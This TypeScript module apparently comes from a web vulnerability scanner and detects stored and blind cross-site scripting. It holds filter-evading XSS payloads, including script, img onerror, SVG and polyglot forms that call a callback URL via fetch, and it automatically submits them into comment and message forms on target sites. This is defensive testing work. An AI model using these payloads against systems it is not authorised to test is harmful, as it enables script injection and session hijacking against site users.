import axios from 'axios';
import { DiscoveredPage } from '../../discovery/crawler';
import { CreateVulnerabilityInput } from '../../../db/models/vulnerability';
import { Scanner } from '../scannerRegistry';
import { CallbackServer, ensureCallbackServer } from '../../callback/callbackServer';
import { scanLogger } from '../../../config/logger';

// Stored XSS payload — uses callback server for blind XSS detection too
const STORED_XSS_MARKER = 'sc_xss_stored_';

// Payloads that survive sanitization and execute asynchronously
const STORED_PAYLOADS = [
  // Classic stored with unique marker
  (marker: string) => `<scRiPt>fetch('CALLBACK_URL')</scRiPt><!--${marker}-->`,
  // Image onerror — often bypasses filters
  (marker: string) => `<img src=x onerror="fetch('CALLBACK_URL')"  data-id="${marker}">`,
  // SVG variant
  (marker: string) => `<svg><script>fetch('CALLBACK_URL')</script><!--${marker}--></svg>`,
  // Polyglot
  (marker: string) => `"></textarea><script>fetch('CALLBACK_URL')</script><!--${marker}-->`,
];

async function fetchPage(url: string, authConfig?: Record<string, any>): Promise<string> {
  const r = await axios.get(url, {
    timeout: 10_000, validateStatus: () => true,
    headers: { 'User-Agent': 'SecurityCopilot/1.0', ...(authConfig?.headers ?? {}) },
    transformResponse: [(d) => d],
  });
  return String(r.data ?? '');
}

export const storedXssScanner: Scanner = {
  name: 'stored-xss',

  async run(page: DiscoveredPage, authConfig?: Record<string, any>): Promise<CreateVulnerabilityInput[]> {
    const findings: CreateVulnerabilityInput[] = [];
    if (page.forms.length === 0) return findings;

    // Start callback server for blind XSS
    let callbackBaseUrl = '';
    try {
      callbackBaseUrl = await ensureCallbackServer();
    } catch { /* callback unavailable — still test reflected */ }

    const { CallbackServer: CS } = await import('../../callback/callbackServer');

    for (const form of page.forms) {
      // Skip login/search forms — focus on comment, post, message forms
      const hasTextArea = form.inputs.some(i => i.type === 'textarea' || i.name.toLowerCase().includes('comment') || i.name.toLowerCase().includes('message') || i.name.toLowerCase().includes('content') || i.name.toLowerCase().includes('body') || i.name.toLowerCase().includes('text') || i.name.toLowerCase().includes('description'));
      if (!hasTextArea) continue;

      for (const targetInput of form.inputs) {
        if (['password', 'hidden', 'file', 'submit', 'button', 'email', 'tel'].includes(targetInput.type)) continue;

        // Create unique marker for this test
        const marker = `${STORED_XSS_MARKER}${Date.now().toString(36)}`;
        const token = callbackBaseUrl
          ? CS.createToken(page.url, targetInput.name, page.url, 'blind-xss')
          : '';
        const callbackUrl = token ? `${callbackBaseUrl}/${token}` : '';

        // Build payload with callback
        const payloadFn = STORED_PAYLOADS[0];
        const payload = callbackUrl
          ? payloadFn(marker).replace('CALLBACK_URL', callbackUrl)
          : `<${marker}>${marker}</${marker}>`;

        try {
          // Submit the form with XSS payload
          const formData: Record<string, string> = {};
          form.inputs.forEach(i => {
            formData[i.name] = i.type === 'email' ? 'test@test.com' :
              i.type === 'number' ? '1' : 'test value';
          });
          formData[targetInput.name] = payload;

          const submitRes = await axios({
            method: form.method.toLowerCase() as 'get' | 'post',
            url: form.action,
            ...(form.method === 'GET' ? { params: formData } : { data: new URLSearchParams(formData).toString() }),
            headers: {
              'Content-Type': 'application/x-www-form-urlencoded',
              'User-Agent': 'SecurityCopilot/1.0',
              ...(authConfig?.headers ?? {}),
            },
            timeout: 10_000, validateStatus: () => true,
          });

          // Wait a moment for server to process
          await new Promise(r => setTimeout(r, 1000));

          // Method 1: Check blind XSS callback
          if (token) {
            await new Promise(r => setTimeout(r, 2000));
            if (CS.hasHit(token)) {
              findings.push({
                scanId: '',
                type: 'stored-xss',
                severity: 'critical',
                title: `Blind Stored XSS in form field "${targetInput.name}" — callback received`,
                rawEvidence: {
                  formAction: form.action,
                  parameter: targetInput.name,
                  payload,
                  callbackReceived: true,
                  detectionMethod: 'blind-xss-callback',
                  impact: 'XSS triggers when admin/user views the content — session hijack possible',
                },
                cvssScore: 9.3,
                cweId: 'CWE-79',
              });
              continue;
            }
          }

          // Method 2: Check if marker appears on current or related pages
          // After submission, re-fetch the same page and any linked pages
          const pagesToCheck = [
            page.url,
            ...(submitRes.headers?.location ? [submitRes.headers.location] : []),
            // Check common "view" pages
            ...page.links.filter(l =>
              l.includes('comment') || l.includes('post') ||
              l.includes('view') || l.includes('message')
            ).slice(0, 3),
          ];

          for (const checkUrl of pagesToCheck) {
            try {
              const checkBody = await fetchPage(checkUrl, authConfig);
              if (checkBody.includes(marker)) {
                // Found our marker — check if it's unescaped
                const isUnescaped = checkBody.includes(`<${marker}`) ||
                  checkBody.includes(`onerror`) ||
                  checkBody.includes(`onload`);

                if (isUnescaped) {
                  findings.push({
                    scanId: '',
                    type: 'stored-xss',
                    severity: 'critical',
                    title: `Stored XSS in form field "${targetInput.name}"`,
                    rawEvidence: {
                      submitUrl: form.action,
                      foundOnUrl: checkUrl,
                      parameter: targetInput.name,
                      markerFound: true,
                      payload,
                      detectionMethod: 'stored-reflection-check',
                    },
                    cvssScore: 9.3,
                    cweId: 'CWE-79',
                  });
                  break;
                }
              }
            } catch { /* skip */ }
          }

        } catch (err) {
          scanLogger.debug({ form: form.action, input: targetInput.name, err }, 'Stored XSS test failed');
        }
      }
    }

    return findings;
  },
};
